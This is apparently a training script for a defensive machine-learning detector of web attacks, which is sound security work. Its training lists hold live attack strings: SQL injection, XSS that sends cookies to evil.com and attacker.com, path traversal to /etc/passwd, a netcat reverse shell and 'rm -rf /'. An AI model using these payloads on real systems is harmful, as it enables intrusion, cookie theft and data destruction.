"""
AI-Based Web Attack Detection - Model Training Script
Trains a Random Forest classifier to detect SQL Injection and XSS attacks.
Run this script once to generate model.pkl before starting the FastAPI service.
"""

import pickle
import numpy as np
import pandas as pd
from sklearn.ensemble import RandomForestClassifier
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.pipeline import Pipeline
from sklearn.model_selection import train_test_split
from sklearn.metrics import classification_report, accuracy_score
import re

# ─── Training Data ────────────────────────────────────────────────────────────

# Safe requests
SAFE_SAMPLES = [
    "GET /api/users/profile HTTP/1.1",
    "POST /api/login username=admin&password=secret123",
    "GET /search?q=python+tutorial",
    "GET /products?category=electronics&page=2",
    "POST /api/comments body=This+is+a+great+article",
    "GET /api/orders?user_id=42&status=pending",
    "PUT /api/profile name=John&email=john@example.com",
    "GET /blog/post/how-to-learn-javascript",
    "POST /api/signup username=alice&email=alice@test.com",
    "GET /api/weather?city=London&unit=metric",
    "DELETE /api/cart/item/5",
    "GET /images/logo.png",
    "POST /api/feedback rating=5&comment=Excellent+service",
    "GET /api/notifications?limit=10&offset=0",
    "PATCH /api/settings theme=dark&language=en",
    "GET /api/search?q=machine+learning+basics",
    "POST /api/upload filename=report.pdf&size=1024",
    "GET /api/analytics?from=2024-01-01&to=2024-12-31",
    "GET /home",
    "GET /about",
    "POST /contact name=Bob&message=Hello+there",
    "GET /api/products?sort=price_asc&limit=20",
    "GET /dashboard",
    "GET /api/users?role=admin&active=true",
    "POST /api/orders product_id=123&qty=2",
    "GET /api/reports/monthly?year=2024&month=11",
]

# SQL Injection samples
SQL_INJECTION_SAMPLES = [
    "GET /api/users?id=1 OR 1=1--",
    "POST /login username=admin'--&password=anything",
    "GET /products?id=1; DROP TABLE users;--",
    "GET /search?q=' UNION SELECT username,password FROM users--",
    "POST /api/data value=' OR '1'='1",
    "GET /user?id=1 AND SLEEP(5)--",
    "GET /api?id=1; SELECT * FROM information_schema.tables",
    "POST /login user=admin' OR 'x'='x&pass=anything",
    "GET /page?id=1 UNION ALL SELECT NULL,NULL,NULL--",
    "GET /api/exec?cmd='; exec xp_cmdshell('whoami')--",
    "POST /search query=1' AND '1'='1",
    "GET /item?id=5 OR 1=1 UNION SELECT table_name FROM information_schema",
    "GET /api?input='; INSERT INTO admin VALUES ('hacker','pwned')--",
    "POST /auth user=' OR 1=1 LIMIT 1--&pwd=test",
    "GET /view?name=a' HAVING 1=1--",
    "GET /report?id=3 AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))",
    "POST /data value=1 OR SLEEP(5)#",
    "GET /api/users?filter=id=1 OR id=2 UNION SELECT * FROM secrets",
    "GET /search?q=test' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version)),1)--",
    "GET /api?id=1; WAITFOR DELAY '0:0:5'--",
    "POST /login usr='; UPDATE users SET password='hacked'--",
    "GET /product?cat=1 AND (SELECT COUNT(*) FROM sysobjects)>0--",
    "GET /api?id=0 UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables",
    "POST /query sql=SELECT * FROM users WHERE 1=1",
    "GET /api/data?id=1 AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))",
]

# XSS samples
XSS_SAMPLES = [
    "POST /comment body=<script>alert('XSS')</script>",
    "GET /search?q=<img src=x onerror=alert(document.cookie)>",
    "POST /profile name=<script>document.location='http://evil.com?c='+document.cookie</script>",
    "GET /api?callback=<script>eval(atob('YWxlcnQoMSk='))</script>",
    "POST /feedback msg=<svg onload=alert(1)>",
    "GET /page?url=javascript:alert('xss')",
    "POST /data value=<body onload=alert('xss')>",
    "GET /search?q=<iframe src='javascript:alert(1)'></iframe>",
    "POST /comment text=<a href='javascript:void(0)' onmouseover='alert(1)'>click</a>",
    "GET /view?name=<input type='text' onfocus='alert(1)' autofocus>",
    "POST /api/save data=<script>fetch('https://attacker.com/?c='+btoa(document.cookie))</script>",
    "GET /redirect?url=data:text/html,<script>alert(document.domain)</script>",
    "POST /user bio=<img src='x' onerror='this.src=\"http://attacker.com/\"+document.cookie'>",
    "GET /api?cb=<script>window.location='http://evil.com?cookie='+document.cookie</script>",
    "POST /html content=<details open ontoggle=alert(1)>",
    "GET /search?q=<ScRiPt>alert(String.fromCharCode(88,83,83))</ScRiPt>",
    "POST /comment txt=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "GET /api?val=<object data='javascript:alert(1)'>",
    "POST /data x=<embed src='javascript:alert(1)'>",
    "GET /view?id=<video src=1 onerror=alert(1)>",
    "POST /comment text=';alert(String.fromCharCode(88,83,83))//'",
]

# Path Traversal / LFI samples
PATH_TRAVERSAL_SAMPLES = [
    "GET /download?file=../../../../etc/passwd",
    "GET /images?path=..%2F..%2F..%2Fvar%2Flog%2Fauth.log",
    "GET /view?resource=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2Fpasswd",
    "GET /api/config?file=..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "GET /logs?path=/proc/self/environ",
]

# Command Injection samples
COMMAND_INJECTION_SAMPLES = [
    "GET /exec?cmd=ls%20-al%20/etc;uname -a",
    "POST /deploy body=version=1;nc%2010.0.0.1%209999%20-e%20/bin/sh",
    "GET /run?cmd=$(whoami)",
    "POST /shell body=`cat /etc/passwd`",
    "GET /ping?host=127.0.0.1&&rm%20-rf%20/",
]

def extract_features(request_str: str) -> dict:
    """Extract security-relevant features from a raw request string."""
    req = request_str.lower()
    return {
        "raw": request_str,
        "length": len(request_str),
        "has_script_tag": int("<script" in req or "</script>" in req),
        "has_union": int(" union " in req or "union+" in req or "union%20" in req),
        "has_select": int("select " in req or "select+" in req),
        "has_drop": int("drop " in req or "drop+" in req),
        "has_insert": int("insert " in req or "insert+" in req),
        "has_sql_comment": int("--" in req or "#" in req or "/*" in req),
        "has_or_1_1": int("or 1=1" in req or "or+1=1" in req or "' or '" in req),
        "has_sleep": int("sleep(" in req or "waitfor" in req),
        "has_onerror": int("onerror=" in req),
        "has_onload": int("onload=" in req or "onmouseover=" in req or "onfocus=" in req),
        "has_js_protocol": int("javascript:" in req or "vbscript:" in req),
        "has_img_svg": int("<img" in req or "<svg" in req or "<iframe" in req),
        "has_xss_chars": int("<" in req and ">" in req),
        "has_exec": int("exec(" in req or "xp_cmdshell" in req),
        "has_information_schema": int("information_schema" in req),
        "has_alert": int("alert(" in req),
        "has_eval": int("eval(" in req or "atob(" in req),
        "has_cookie_access": int("document.cookie" in req),
        "has_path_traversal": int("../" in req or "..\\" in req or "/etc/passwd" in req or "proc/self/environ" in req),
        "has_command_injection": int(";" in req or "&&" in req or "||" in req or "`" in req or "$()" in req or re.search(r"\b(bash|sh|nc |curl |wget |python|perl|system\()\b", req) is not None),
        "single_quotes": req.count("'"),
        "special_chars": sum(1 for c in req if c in ";<>=!%#"),
    }

def build_dataset():
    """Build the training dataset from samples."""
    data = []
    
    # Label: 0 = safe, 1 = attack
    for s in SAFE_SAMPLES:
        features = extract_features(s)
        features["label"] = 0
        features["attack_type"] = "safe"
        data.append(features)
    
    for s in SQL_INJECTION_SAMPLES:
        features = extract_features(s)
        features["label"] = 1
        features["attack_type"] = "sql_injection"
        data.append(features)
    
    for s in XSS_SAMPLES:
        features = extract_features(s)
        features["label"] = 1
        features["attack_type"] = "xss"
        data.append(features)

    for s in PATH_TRAVERSAL_SAMPLES:
        features = extract_features(s)
        features["label"] = 1
        features["attack_type"] = "path_traversal"
        data.append(features)

    for s in COMMAND_INJECTION_SAMPLES:
        features = extract_features(s)
        features["label"] = 1
        features["attack_type"] = "command_injection"
        data.append(features)
    
    return pd.DataFrame(data)

def train():
    print("=" * 60)
    print("  AI Attack Detection - Model Training")
    print("=" * 60)
    
    # Build dataset
    df = build_dataset()
    print(f"\n📊 Dataset: {len(df)} samples")
    print(f"   Safe:   {len(df[df.label == 0])}")
    print(f"   Attack: {len(df[df.label == 1])}")
    
    # Feature columns (numeric)
    feature_cols = [
        "length", "has_script_tag", "has_union", "has_select", "has_drop",
        "has_insert", "has_sql_comment", "has_or_1_1", "has_sleep",
        "has_onerror", "has_onload", "has_js_protocol", "has_img_svg",
        "has_xss_chars", "has_exec", "has_information_schema", "has_alert",
        "has_eval", "has_cookie_access", "has_path_traversal", "has_command_injection",
        "single_quotes", "special_chars",
    ]
    
    X_numeric = df[feature_cols].values
    y = df["label"].values
    raw_texts = df["raw"].values
    
    # TF-IDF on raw text
    tfidf = TfidfVectorizer(
        analyzer="char_wb",
        ngram_range=(2, 4),
        max_features=500,
        lowercase=True
    )
    X_tfidf = tfidf.fit_transform(raw_texts).toarray()
    
    # Combine features
    X = np.hstack([X_numeric, X_tfidf])
    
    # Train/test split
    X_train, X_test, y_train, y_test = train_test_split(
        X, y, test_size=0.2, random_state=42, stratify=y
    )
    
    # Train Random Forest
    print("\n🤖 Training Random Forest Classifier...")
    clf = RandomForestClassifier(
        n_estimators=200,
        max_depth=15,
        min_samples_split=2,
        class_weight="balanced",
        random_state=42,
        n_jobs=-1
    )
    clf.fit(X_train, y_train)
    
    # Evaluate
    y_pred = clf.predict(X_test)
    accuracy = accuracy_score(y_test, y_pred)
    print(f"\n✅ Accuracy: {accuracy:.4f} ({accuracy*100:.2f}%)")
    print("\n📋 Classification Report:")
    print(classification_report(y_test, y_pred, target_names=["Safe", "Attack"]))
    
    # Save model artifacts
    model_artifacts = {
        "classifier": clf,
        "tfidf": tfidf,
        "feature_cols": feature_cols,
        "version": "1.0.0"
    }
    
    with open("models/model.pkl", "wb") as f:
        pickle.dump(model_artifacts, f)
    
    print("💾 Model saved to models/model.pkl")
    print("\n🚀 Ready to start FastAPI service!")

if __name__ == "__main__":
    import os
    os.makedirs("models", exist_ok=True)
    train()
